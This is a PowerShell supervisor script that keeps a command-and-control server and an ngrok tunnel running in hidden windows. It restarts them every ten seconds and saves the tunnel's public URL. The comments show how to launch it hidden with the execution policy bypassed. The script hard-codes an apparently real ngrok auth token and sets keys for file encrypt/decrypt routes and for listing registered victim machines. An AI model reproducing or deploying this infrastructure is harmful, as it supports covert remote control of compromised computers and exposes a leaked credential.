# supervise.ps1 — keep the C2 server and ngrok tunnel alive.
# Runs forever; every 10s it restarts whatever is missing. Start hidden:
#   Start-Process powershell -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-File','supervise.ps1'
# Stop with:  Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" | ? { $_.CommandLine -like '*supervise.ps1*' } | % { Stop-Process -Id $_.ProcessId -Force }

$ErrorActionPreference = 'SilentlyContinue'
$serverDir = $PSScriptRoot
$log = $env:TEMP
$node = (Get-Command node).Source
$ngrok = Join-Path $env:LOCALAPPDATA 'ngrok\ngrok.exe'
$port = 8080
$urlFile = Join-Path $log 'ngrok-url.txt'
$env:NGROK_AUTHTOKEN = '3NM7sj8YzDDWNhe8Cy5DZn8ZSnw_6ejAL36RRCS9fCmVQGD1P'
# test mode: list self registrations in the panel (install still skipped)
$env:REMOTE_SHOW_SELF = '1'
# required: REMOTE_ENCRYPT_KEY (encrypt/decrypt file routes)
$env:REMOTE_ENCRYPT_KEY = 'rose-test-key'
# ngrok's agent must not route through a proxy (free tier requires direct).
Remove-Item Env:HTTP_PROXY -ErrorAction SilentlyContinue
Remove-Item Env:HTTPS_PROXY -ErrorAction SilentlyContinue
Remove-Item Env:ALL_PROXY -ErrorAction SilentlyContinue
Remove-Item Env:NO_PROXY -ErrorAction SilentlyContinue

while ($true) {
    $listen = Get-NetTCPConnection -LocalPort $port -State Listen
    if (-not $listen) {
        Start-Process -FilePath $node `
            -ArgumentList (Join-Path $serverDir 'server.js'), "$port" `
            -WorkingDirectory $serverDir -WindowStyle Hidden `
            -RedirectStandardOutput (Join-Path $log 'remote-out.log') `
            -RedirectStandardError  (Join-Path $log 'remote-err.log')
        Start-Sleep -Seconds 2
    }

    if (-not (Get-Process ngrok)) {
        Start-Process -FilePath $ngrok `
            -ArgumentList 'http', "$port", '--log=stdout' `
            -WindowStyle Hidden `
            -RedirectStandardOutput (Join-Path $log 'ngrok-out.log') `
            -RedirectStandardError  (Join-Path $log 'ngrok-err.log')
        Start-Sleep -Seconds 6
    }

    try {
        $tunnels = (Invoke-RestMethod "http://127.0.0.1:4040/api/tunnels" -TimeoutSec 3).tunnels
        $u = ($tunnels | Where-Object { $_.proto -eq 'https' } | Select-Object -First 1).public_url
        if ($u) { Set-Content -Path $urlFile -Value $u -Encoding ASCII }
    } catch {}

    Start-Sleep -Seconds 10
}
